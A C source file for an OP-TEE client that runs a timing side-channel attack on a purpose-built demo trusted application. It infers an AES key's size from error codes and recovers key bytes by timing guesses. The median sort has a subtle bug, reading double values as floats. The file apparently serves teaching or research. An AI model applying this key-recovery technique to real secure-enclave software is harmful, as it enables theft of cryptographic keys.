#include <err.h>
#include <stdio.h>
#include <stdlib.h>
#include <time.h>
#include <unistd.h>
#include <string.h>

/* OP-TEE TEE client API (built by optee_client) */
#include <tee_client_api.h>

/* For the UUID (found in the TA's h-file(s)) */
#include <attack_ta.h>

/* Local includes & definitions */
#include "timing_attack.h"

/* Set the number of tries for each byte in key */
#define NUMBER_OF_TRIES 4

/* Set the number of bytes to end timing attack early */
#define NUMBER_OF_BYTES 4

/* Timing struct for byte */
typedef struct {
    uint8_t byte;
    double median_time;
} byte_timing_t;

/* Compare functions for qsort() descending order */
static int compare(const void* a, const void* b) {
	float fa = *(const float*) a;
	float fb = *(const float*) b;
	return (fa < fb) - (fa > fb);
}
static int compare_timing(const void *a, const void *b) {
    const byte_timing_t *pa = (const byte_timing_t *)a;
    const byte_timing_t *pb = (const byte_timing_t *)b;
    
    return (pa->median_time < pb->median_time) -
		(pa->median_time > pb->median_time);
}

/* Helper function to print hex data */
static void print_hex(const char *label, const uint8_t *data, uint32_t len)
{
	printf("%s: ", label);
	for (uint32_t i = 0; i < len; i++) {
		printf("%02x", data[i]);
	}
	printf("\n");
}

/* Function to verify key with TA */
static TEEC_Result verify_key(
	TEEC_Session* sess, uint8_t* buffer,
	uint32_t size, uint32_t* result)
{
	TEEC_Operation op;
	uint32_t err_origin;
	memset(&op, 0, sizeof(op));
	op.paramTypes = TEEC_PARAM_TYPES(TEEC_MEMREF_TEMP_INPUT,
									TEEC_VALUE_OUTPUT,
									TEEC_NONE,
									TEEC_NONE);
	op.params[0].tmpref.buffer = buffer;
	op.params[0].tmpref.size = size;

	TEEC_Result res = TEEC_InvokeCommand(sess, TA_ATTACK_CMD_VERIFY_KEY, &op, &err_origin);
	
	if (res == TEEC_SUCCESS) *result = op.params[1].value.a;
	return res;
}

/* Function to try buffer NUMBER_OF_TRIES times and return median */
static double try_to_hack(
	TEEC_Session* sess, uint8_t* buffer,
	uint32_t size, uint32_t* result)
{
	double timings[NUMBER_OF_TRIES];
    struct timespec start, end;

	// Record elapsed time for each try
	for (int i = 0; i < NUMBER_OF_TRIES; i++) {
		clock_gettime(CLOCK_MONOTONIC, &start);
		verify_key(sess, buffer, size, result);
		clock_gettime(CLOCK_MONOTONIC, &end);
		timings[i] = (end.tv_sec - start.tv_sec) +
			(end.tv_nsec - start.tv_nsec) / 1e9;
	}

	// Sort and return median value
	qsort(timings, NUMBER_OF_TRIES, sizeof(double), compare);
	return timings[NUMBER_OF_TRIES / 2];
}

/* Function to find next byte in key */
static uint8_t find_next_byte(
	TEEC_Session* sess, uint8_t* buffer,
	uint32_t size, uint32_t* pos)
{
	// Does nothing if passed the limit
	if (*pos >= size) return 0;
	byte_timing_t measurements[256];

	// Some formatting
	printf("\t\tCurrent position: %u/%u\n", *pos, size);
	char str[100];
	int offset = 0;
	for (int i = 0; i < *pos; i++)
		sprintf(str + (i * 2), "%02x", buffer[i]);
	str[(*pos) * 2] = '\0';

	// Try 256 possible values
	for (uint16_t value = 0; value < 256; value++) {
		uint32_t result;
		buffer[*pos] = (uint8_t)value;
		measurements[value].byte = (uint8_t)value;
		measurements[value].median_time = try_to_hack(
			sess, buffer, size, &result
		);
		if (value % 32 == 0) printf("\t\t\tChecking %.1f%%...\n", (float)value / 2.56);
	}

	// Sort and return median value
	qsort(measurements, 256, sizeof(byte_timing_t), compare_timing);
	printf(
		"\t\t\tUpdated guess: %s%02x (median: %.4fs)\n", str,
		measurements[0].byte, measurements[0].median_time
	);
	return measurements[0].byte;
}

/* Timing attack entry point */
void main_timing_attack(void)
{
    // Main TEE variables
	TEEC_Result res;
	TEEC_Context ctx;
	TEEC_Session sess;
	TEEC_Operation op;
	TEEC_UUID uuid = TA_ATTACK_UUID;
	uint32_t err_origin;
	uint8_t key_buffer[32];

	// ==========================================================
	// Intro: setup context, session and make unknown key
	// ==========================================================	

	printf("\n===  Timing attack ===\n\n"); 
	printf("The goal of the attack is to guess an auto-generated\n");
	printf("AES key of size 128, 192 or 256, using timing analysis\n");
	printf("and exception checking.\n\n");

	/* Initialize a context connecting us to the TEE */
	res = TEEC_InitializeContext(NULL, &ctx);
	if (res != TEEC_SUCCESS)
		errx(1, "TEEC_InitializeContext failed with code 0x%x", res);

	/*
	* Open a session to the "attack" TA, the TA will print "attack"
	* in the log when the session is created.
	*/
	res = TEEC_OpenSession(&ctx, &sess, &uuid,
				TEEC_LOGIN_PUBLIC, NULL, NULL, &err_origin);
	if (res != TEEC_SUCCESS)
		errx(1, "TEEC_Opensession failed with code 0x%x origin 0x%x",
			res, err_origin);

	printf("1. Creating random AES key (size unknown to attacker)...\n");
	memset(&op, 0, sizeof(op));
	op.paramTypes = TEEC_PARAM_TYPES(TEEC_VALUE_INPUT,
									TEEC_NONE,
									TEEC_NONE,
									TEEC_NONE);
	op.params[0].value.a = AES_KEY_SIZE_192; /* 24 bytes */

	res = TEEC_InvokeCommand(&sess, TA_ATTACK_CMD_CREATE_KEY, &op, &err_origin);
	if (res != TEEC_SUCCESS)
		errx(1, "CREATE_KEY failed with code 0x%x origin 0x%x", res, err_origin);

	// ==========================================================
	// Attack: find key without previous information
	// ==========================================================	
	printf("2. Find key progressively\n");

	// Find key size
	printf("\ta. Try to find size of key by checking errors...\n");
	memset(&key_buffer, 0, sizeof(key_buffer));
	uint32_t possible_sizes[] = {
		AES_KEY_SIZE_128,
		AES_KEY_SIZE_192,
		AES_KEY_SIZE_256
	};
	uint32_t correct_size = 0;
	for (int i = 0; i < sizeof(possible_sizes)/sizeof(uint32_t); i++) {
		uint32_t result;
		res = verify_key(
			&sess, key_buffer, possible_sizes[i], &result
		);
		
		// Unknown error
		if (res != TEEC_SUCCESS && res != TEEC_ERROR_BAD_PARAMETERS)
			errx(1, "VERIFY_KEY failed with code 0x%x origin 0x%x", res, err_origin);
	
		if (res == TEEC_SUCCESS) correct_size = possible_sizes[i];
	}
	printf("\t\tKey size: %u bytes\n", correct_size);

	// Brute force key
	printf("\tb. Try to find first %u bytes of key...\n", NUMBER_OF_BYTES);
	memset(&key_buffer, 0, sizeof(key_buffer));
	uint32_t pos = 0;
	uint32_t count = (correct_size < NUMBER_OF_BYTES)? correct_size: NUMBER_OF_BYTES;
	while (pos < count) {
		uint8_t byte = find_next_byte(
			&sess, key_buffer, correct_size, &pos
		);
		key_buffer[pos] = byte;
		pos++;
	}
	printf("\t\t-> Completed guess of %u bytes of key\n", count);
	uint8_t key_guess[NUMBER_OF_BYTES];
	memcpy(key_guess, key_buffer, count);
	
	// ==========================================================
	// Wrap up
	// ==========================================================

	printf("3. Outputting key for comparison\n");
	memset(&op, 0, sizeof(op));
	memset(key_buffer, 0, sizeof(key_buffer));
	
	op.paramTypes = TEEC_PARAM_TYPES(TEEC_MEMREF_TEMP_OUTPUT,
									TEEC_NONE,
									TEEC_NONE,
									TEEC_NONE);
	op.params[0].tmpref.buffer = key_buffer;
	op.params[0].tmpref.size = sizeof(key_buffer);

	res = TEEC_InvokeCommand(&sess, TA_ATTACK_CMD_OUTPUT_KEY, &op, &err_origin);
	if (res != TEEC_SUCCESS)
		errx(1, "OUTPUT_KEY failed with code 0x%x origin 0x%x", res, err_origin);

	print_hex("\tKey data: ", key_buffer, op.params[0].tmpref.size);
	printf("\n");

	/*
	* We're done with the TA, close the session and
	* destroy the context.
	*/
	TEEC_CloseSession(&sess);
	TEEC_FinalizeContext(&ctx);

	if (memcmp(key_guess, key_buffer, count) == 0)
		printf("\n=== Timing attack completed successfully! ===\n\n");
	else
		printf("\n=== Timing attack failed to find key! ===\n\n");
}
